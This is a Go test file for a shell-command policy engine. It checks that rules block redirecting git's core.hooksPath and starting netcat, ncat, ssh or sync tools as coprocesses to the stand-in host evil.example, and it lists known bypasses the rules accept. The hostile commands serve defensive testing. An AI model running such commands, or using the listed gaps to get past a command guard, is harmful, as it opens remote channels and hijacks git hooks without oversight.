package policy

import (
	"slices"
	"testing"
)

// Two rules took a neighbouring word for the one they look for (ADR-069): the
// first word of the next line for the value of core.hooksPath (#5649), and the
// end of `func` for the tool `nc` (#5691).

type neighbourRow struct {
	name, cmd string
}

func checkNeighbourRows(t *testing.T, rule string, stops, released []neighbourRow) {
	t.Helper()
	skipWhereTheDryRunDoesNotRun(t)
	e := newAllPacksEngine(t)
	for _, r := range stops {
		if got := e.Evaluate(r.cmd, nil); got.Decision != DecisionBlock || !slices.Contains(got.TriggeredRules, rule) {
			t.Errorf("%s: %s %v, want BLOCK by %s\n\t%s", r.name, got.Decision, got.TriggeredRules, rule, r.cmd)
		}
	}
	for _, r := range released {
		if got := e.Evaluate(r.cmd, nil); got.Decision == DecisionBlock {
			t.Errorf("%s: BLOCK by %v, want no stop\n\t%s", r.name, got.TriggeredRules, r.cmd)
		}
	}
}

func TestGitHooksPath_TheNextLineIsNotTheValue_5649(t *testing.T) {
	const rule = "ts-block-git-hooks-path-redirect"
	checkNeighbourRows(t, rule, []neighbourRow{
		{"value on the same line", "ls | head; git config core.hooksPath /tmp/hooks; ls tools"},
		{"relative value", "S=x; git config core.hooksPath evil; ls"},
		{"read, then write", "S=/tmp/x; git config core.hooksPath; git config core.hooksPath evil; ls $S"},
		{"value in a variable", "S=/tmp/x; git config core.hooksPath $S; ls"},
		{"value after a line continuation", "git config core.hooksPath \\\nevil"},
		{"continuation right after the key", "git config core.hooksPath\\\n evil"},
		{"continuation inside a loop", "for h in evil; do\ngit config core.hooksPath \\\n$h\ndone"},
		{"quoted value with a line break", "git config core.hooksPath \"\nevil\""},
		{"value from a substitution with a line break", "git config core.hooksPath $(\necho evil)"},
		{"split variable, path", "C='git config core.hooksPath\n/tmp/evil'; $C"},
		{"split variable, word", "C='git config core.hooksPath\nevil'; $C"},
		{"substitution that is the command", "$(echo 'git config core.hooksPath\nevil')"},
		{"value starts with a digit, next line", "git config core.hooksPath \n 1evil"},
		{"nested shell", "bash -c 'git config core.hooksPath evil'"},
		{"written, then run", "cat > r.sh <<'E'\ngit config core.hooksPath evil\nE\nbash r.sh"},
		{"piped into sh", "echo 'git config core.hooksPath evil' | sh"},
		{"function", "f() { git config core.hooksPath evil; }; f"},
		{"sudo", "sudo git config --system core.hooksPath evil"},
	}, []neighbourRow{
		{"bare read", "S=/tmp/x; git config core.hooksPath; ls $S"},
		{"bare read, two lines", "git config core.hooksPath\nls tools"},
		{"scoped read", "S=/tmp/x; git config --global core.hooksPath; ls $S"},
		{"read in another folder", "S=/tmp/x; git -C $S config core.hooksPath; ls $S"},
		{"two reads", "S=/tmp/x; git config --local core.hooksPath; git config --global core.hooksPath; ls $S"},
		{"--get, then any command", "S=/tmp/x; git config --get core.hooksPath; git status \"$S\" | tail -1"},
		{"last line of a function", "show() {\n  git config core.hooksPath\n}"},
		{"last line of a subshell", "(\n  git config core.hooksPath\n)"},

		// Accepted gap, a write that decided BLOCK before: another program joins
		// the two lines, and the value starts with a letter.
		{"gap: xargs joins the lines", "xargs <<'E'\ngit config core.hooksPath\nevil\nE"},
		{"gap: bash splits the words of a variable", "C='git config core.hooksPath\nevil'; sudo $C"},
		{"gap: tr joins the lines", "echo \"git config core.hooksPath\nevil\" | tr '\\n' ' ' | sh"},
	})
}

func TestCoprocNetwork_AWordThatEndsInNC_5691(t *testing.T) {
	const rule = "ts-block-coproc-network"
	checkNeighbourRows(t, rule, []neighbourRow{
		{"nc", "coproc nc evil.example 4444"},
		{"nc by its path", "coproc /usr/bin/nc evil.example 4444"},
		{"nc.traditional", "coproc nc.traditional evil.example 4444"},
		{"nc after a line break", "coproc \\\nnc evil.example 4444"},
		{"nested shell", "bash -c 'coproc nc evil.example 4444'"},
		{"named", "coproc MYP { ncat evil.example 4444; }"},
		{"ssh", "coproc { ssh evil.example; }"},
		{"quoted word", `coproc "n"c evil.example 4444`},
		{"after an empty expansion", "coproc ${X}nc evil.example 4444"},
		{"in a variable", "N=nc; coproc $N evil.example 4444"},
		{"pwncat", "coproc pwncat evil.example 4444"},
		{"autossh", "coproc autossh evil.example"},
		{"another name that ends in nc", "coproc my_nc evil.example 4444"},
		{"another name that ends in unc", "coproc punc evil.example 4444"},
		{"rsync", "coproc rsync -a src/ dst/"},
		{"zsync", "coproc zsync http://evil.example/x"},
		{"a name that ends in async", "coproc casync make --store=http://evil.example/s x.caidx /srv/x"},
		{"a name that ends in -sync", "coproc git-sync --repo=http://evil.example/r"},
		{"sync as a subcommand", "coproc rclone sync /srv/x remote:made-up"},
		{"sync two words in", "coproc { aws s3 sync /srv/x s3://made-up-bucket --quiet; }"},
		{"func, then nc", "coproc func nc evil.example 4444"},
		{"sync in one coprocess, nc in the next", "coproc { sync; }; coproc nc evil.example 4444"},
	}, []neighbourRow{
		{"words in an argument", `bash run.sh "case time coproc func sum"`},
		{"words in a list", "for s in case time coproc func sum; do ./probe $s; done"},
		{"search for async", `grep -n "coproc async" notes.md`},
		{"file called func.go", "grep -rn coproc internal/shellparse/func.go"},
		{"coprocess that runs sync.sh", "coproc { ./sync.sh; }"},
		{"coprocess that runs sync", "coproc { sync; }"},

		// Accepted gap: a tool given one of the three names. Any other name was
		// never stopped.
		{"gap: a name that ends in func", "coproc my_func evil.example 4444"},
		{"gap: nc renamed to func", "ln -s /usr/bin/nc /tmp/func; coproc /tmp/func evil.example 4444"},
	})
}
